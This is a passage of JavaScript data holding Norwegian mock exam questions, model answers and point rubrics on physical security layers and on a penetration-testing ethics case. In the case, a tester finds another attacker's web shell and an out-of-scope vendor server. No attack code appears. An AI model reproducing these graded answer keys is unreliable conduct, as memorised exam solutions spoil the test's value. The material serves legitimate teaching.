    "<p>Figuren viser fire lag rundt serverskapet til Fjordlaks AS: tomtegrensen, bygget, serverrommet og selve skapet.</p>",
    [p("A)", 1, "Hva kalles prinsippet figuren viser, og hva er poenget med det?", "maks to setninger",
       "<p><b>Lag-på-lag</b> (forsvar i dybden): flere uavhengige barrierer, så en angriper som kommer gjennom ett lag, fortsatt må gjennom de neste.</p>",
       [[0.5, "Lag-på-lag / forsvar i dybden."], [0.5, "Ett brutt lag er ikke nok for angriperen."]]),
     p("B)", 2, "Gi ett konkret tiltak for hvert av de fire lagene.", "kort liste",
       "<p>Tomt: gjerde og belysning. Bygg: adgangskort og resepsjon. Serverrom: kortleser + PIN, logging og kamera. Skap: låst rack med egen nøkkel eller sensor på døra.</p>",
       [[0.5, "Tomt."], [0.5, "Bygg."], [0.5, "Serverrom."], [0.5, "Skap."]]),
     p("C)", 2, "Hvorfor må et fysisk sikringssystem både forsinke og oppdage? Bruk en glassvegg som eksempel, og si hva som må være oppfylt for at forsinkelsen er stor nok.", "maks tre setninger",
       "<p>Barrieren skal bare holde angriperen lenge nok til at innbruddet blir <b>oppdaget</b> og noen rekker å <b>reagere</b>. En glassvegg forsinker lite, men en låst dør gjør at angriperen må knuse glass, som gir støy, spor og alarm. Forsinkelsen er stor nok når den varer <b>lenger enn tiden det tar å oppdage innbruddet og få noen fram</b>.</p>",
       [[0.5, "Forsinkelse kjøper tid til oppdagelse og respons."], [0.5, "Glassvegg-eksempelet (knusing gir alarm/spor)."], [1, "Forsinkelse > tid til oppdagelse + respons."]])],
    [src("H2026-27", "Glassvegg og låst dør, og hva Bob Inc. bør gjøre etter innbruddet (5p).", "Samme tankegang: barrierer, oppdagelse og respons.")],
    ["Som en løk: du må skrelle av mange lag før du kommer til midten, og hvert lag tar tid, mens alarmen går.",
     "Fysisk sikring = avskrekke, forsinke, oppdage, reagere. Forsinkelsen må være lengre enn tiden det tar å oppdage og rykke ut.",
     "Uten oppdagelse blir enhver barriere bare et spørsmål om tid. Derfor er alarmer, kamera og logger like viktige som låser."],
    { figur: { beskrivelse: "Fire konsentriske lag: tomt, bygg, serverrom og skap." } });

  /* =========================================================================
     DEL 7 · CASE · 10 poeng
     ========================================================================= */
  addE(29, 7, "Fjordlaks AS",
    "<p>Fjordlaks AS har hyret inn penetrasjonstesteren Sigrid til å teste <b>nettbutikken</b> til selskapet. Avtalen er signert av IT-sjefen, Tor, som har myndighet over nettbutikken. Avtalen sier at bare nettbutikken (192.168.20.10) og databasen bak den er med i testen.</p>" +
    "<p>Via en sårbarhet i nettbutikken kommer Sigrid inn på databaseserveren. Der finner hun en ukjent fil, <code>cache.php</code>, som ser ut som et webskall (en bakdør) som en annen angriper har lagt igjen. Fra databaseserveren kan hun også nå en server som tilhører lønnsleverandøren til Fjordlaks.</p>",
    [p("a)", 3, "Sigrid vil bruke webskallet til å finne ut hvor mye angriperen har fått tak i, og ta en kikk på lønnsleverandørens server. Kan hun det? Begrunn.", "maks fire setninger",
       "<p><b>Nei</b> til lønnsleverandøren: serveren er utenfor scope, og Tor har ikke myndighet til å gi tillatelse for et annet selskap; uten skriftlig samtykke fra eieren er det ulovlig inntrengning (straffeloven § 204). Webskallet bør hun heller ikke bruke eller endre: det er spor etter en ekte hendelse, og hun kan ødelegge bevis. Hendelsen er ikke lenger en test, men noe kunden må håndtere.</p>",
       [[1, "Lønnsleverandøren: utenfor scope / Tor har ikke myndighet."], [1, "Krever skriftlig samtykke fra eier / § 204."], [1, "Ikke bruke webskallet: bevis / ekte hendelse."]]),
     p("b)", 3, "Hva bør Sigrid gjøre nå? Beskriv konkrete steg og begrunn hvert.", "maks fire setninger",
       "<p>1) <b>Stoppe</b> videre testing på databaseserveren, så hun ikke forstyrrer en pågående hendelse. 2) <b>Dokumentere</b> det hun har funnet og gjort (tidspunkter, filsti, hash av fila) uten å endre noe, så det kan brukes i etterforskningen. 3) <b>Varsle</b> kontaktpersonen Tor straks, slik avtalen sier, så Fjordlaks kan starte hendelseshåndtering.</p>",
       [[1, "Stoppe, med begrunnelse."], [1, "Dokumentere uten å endre, med begrunnelse."], [1, "Varsle kontaktpersonen, med begrunnelse."]]),
     p("c)", 2, "Tor sier: «Slett webskallet, og ikke ta det med i rapporten. Det ser dårlig ut for oss.» Hva bør Sigrid gjøre?", "maks tre setninger",
       "<p>Hun bør <b>ikke</b> slette det og ikke holde det utenfor rapporten. Sletting ødelegger bevis og fjerner ikke angriperen (det kan finnes flere bakdører), og rapporten skal beskrive det som er funnet. Hun kan anbefale at Fjordlaks lar hendelsesteamet sikre bevis og vurderer å varsle (f.eks. Datatilsynet hvis personopplysninger er rammet).</p>",
       [[1, "Nei: ikke slette (bevis, angriperen kan ha flere veier inn)."], [1, "Funnet skal med i rapporten / varsling vurderes."]]),
     p("d)", 2, "Etter testen vil Sigrid skrive en blogg om funnet, med skjermbilder fra databasen. Kan hun det? Begrunn.", "maks tre setninger",
       "<p>Ikke uten skriftlig samtykke fra Fjordlaks. Resultatene er konfidensielle etter avtalen, og skjermbildene kan inneholde personopplysninger og avsløre sårbarheter som ennå ikke er rettet.</p>",
       [[1, "Nei uten samtykke / taushetsplikt i avtalen."], [1, "Personopplysninger og urettede sårbarheter."]])],
    [src("H2026-28", "Bobs Pizzeria: pentest som havner i kjernekraftverkets nett, fullmakt og sletting av spor (10p).", "Samme case-type: scope, myndighet, stopp-dokumenter-varsle og bevis."), src("H2025-13", "Straffeloven § 204 (1p).")],
    ["Sigrid er en innleid låsesmed som skulle teste én dør. Hun finner spor etter en ekte tyv og en dør inn til naboen. Hun skal ikke gå inn hos naboen, ikke rydde etter tyven, men si fra med en gang.",
     "Pentest krever skriftlig tillatelse fra noen med myndighet over systemet. Utenfor scope: stopp. Spor av ekte angrep: stopp, dokumenter, varsle. Aldri slett bevis eller skjul funn.",
     "Avtalen (rules of engagement) bør på forhånd si hva testeren gjør ved funn av en ekte kompromittering, og hvem som varsles. Datatilsynet skal ha melding innen 72 timer ved brudd på personopplysningssikkerheten (GDPR art. 33) <i>(ikke pensum)</i>."],
    { figur: { beskrivelse: "Nettbutikk → database → lønnsleverandør, med scope-grense." } });

  /* Hjelpefelt per E-oppgave. Delene har grense (setningstak) som vises i kortet. */
  IN.MOCK2027 = {
    id: "MOCK2027",
    title: "Prøveeksamen 2027",
    minutes: 240,
    points: 100,
    sections: sections,
    oppgaver: tasks
  };
})();
